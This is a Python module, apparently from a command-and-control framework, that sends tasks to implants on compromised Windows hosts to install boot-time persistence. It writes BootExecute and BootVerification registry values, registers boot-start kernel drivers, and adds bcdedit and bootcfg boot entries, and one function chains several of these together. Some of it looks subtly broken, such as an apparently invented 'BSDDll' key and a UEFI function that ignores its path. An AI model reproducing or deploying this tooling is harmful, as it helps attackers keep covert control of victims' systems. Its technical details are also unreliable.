"""
Boot Persistence — Boot-time and early-start persistence mechanisms
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class BootPersistence:
    """
    Boot persistence module
    
    Methods:
    - Boot Execute
    - Boot Verification
    - Boot Drivers
    - Windows Boot Manager
    - UEFI persistence
    - Master Boot Record
    - Volume Boot Record
    """
    
    # Registry paths for boot persistence
    BOOT_EXECUTE = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Session Manager\\BootExecute"
    BOOT_VERIFY = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Session Manager\\BootVerification"
    SERVICES = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Services"
    
    @staticmethod
    def add_boot_execute(implant_id: str, command: str) -> Optional[int]:
        """
        Add to BootExecute (runs very early in boot)
        
        Args:
            implant_id: Beacon ID
            command: Command to execute
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{BootPersistence.BOOT_EXECUTE}" /t REG_MULTI_SZ /d "autocheck autochk *\\n{command}" /f'
        )
    
    @staticmethod
    def add_boot_verification(implant_id: str, command: str) -> Optional[int]:
        """
        Add to BootVerification (runs during boot verification)
        
        Args:
            implant_id: Beacon ID
            command: Command to execute
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{BootPersistence.BOOT_VERIFY}" /t REG_SZ /d "{command}" /f'
        )
    
    @staticmethod
    def add_boot_driver(implant_id: str, name: str, path: str,
                         start_type: str = "0") -> Optional[int]:
        """
        Add a boot-start driver
        
        Args:
            implant_id: Beacon ID
            name: Driver name
            path: Driver path
            start_type: Start type (0 = boot, 1 = system)
            
        Returns:
            Task ID or None
        """
        key = f"{BootPersistence.SERVICES}\\{name}"
        tasks = []
        
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "ImagePath" /t REG_EXPAND_SZ /d "{path}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "Start" /t REG_DWORD /d "{start_type}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "Type" /t REG_DWORD /d "1" /f'  # 1 = kernel driver
        ))
        
        return tasks[0] if tasks else None
    
    @staticmethod
    def add_boot_bsd(implant_id: str, path: str) -> Optional[int]:
        """
        Add to Boot Safe DLL (bsd)
        
        Args:
            implant_id: Beacon ID
            path: DLL path
            
        Returns:
            Task ID or None
        """
        key = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Boot\\BSDDll"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /t REG_SZ /d "{path}" /f'
        )
    
    @staticmethod
    def remove_boot_bsd(implant_id: str) -> Optional[int]:
        """
        Remove Boot Safe DLL
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        key = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Boot\\BSDDll"
        return manager.add_task(
            implant_id,
            f'reg delete "{key}" /f'
        )
    
    @staticmethod
    def add_boot_information(implant_id: str, path: str) -> Optional[int]:
        """
        Add to Boot Information (boot.ini)
        
        Args:
            implant_id: Beacon ID
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'bootcfg /RAW "/DEFAULT=\\"{path}\\" /BOOTLOG" /A /ID 1'
        )
    
    @staticmethod
    def add_uefi_persistence(implant_id: str, path: str) -> Optional[int]:
        """
        Add UEFI boot entry
        
        Args:
            implant_id: Beacon ID
            path: EFI application path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'bcdedit /create /d "HAVEN Boot" /application osloader'
        )
    
    @staticmethod
    def add_uefi_early_launch(implant_id: str, path: str) -> Optional[int]:
        """
        Add early launch boot entry
        
        Args:
            implant_id: Beacon ID
            path: Boot application path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'bcdedit /set {{current}} earlylaunch "{path}"'
        )
    
    @staticmethod
    def remove_boot_execute(implant_id: str) -> Optional[int]:
        """
        Remove BootExecute entries
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{BootPersistence.BOOT_EXECUTE}" /t REG_MULTI_SZ /d "autocheck autochk *" /f'
        )
    
    @staticmethod
    def list_boot_options(implant_id: str) -> Optional[int]:
        """
        List boot options
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'bcdedit /enum'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, name: str, path: str) -> Dict[str, Optional[int]]:
        """
        Create all boot persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Name base
            path: Executable path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["boot_execute"] = BootPersistence.add_boot_execute(implant_id, path)
        results["boot_verification"] = BootPersistence.add_boot_verification(implant_id, path)
        results["boot_driver"] = BootPersistence.add_boot_driver(implant_id, f"{name}_boot", path)
        results["boot_bsd"] = BootPersistence.add_boot_bsd(implant_id, path)
        return results
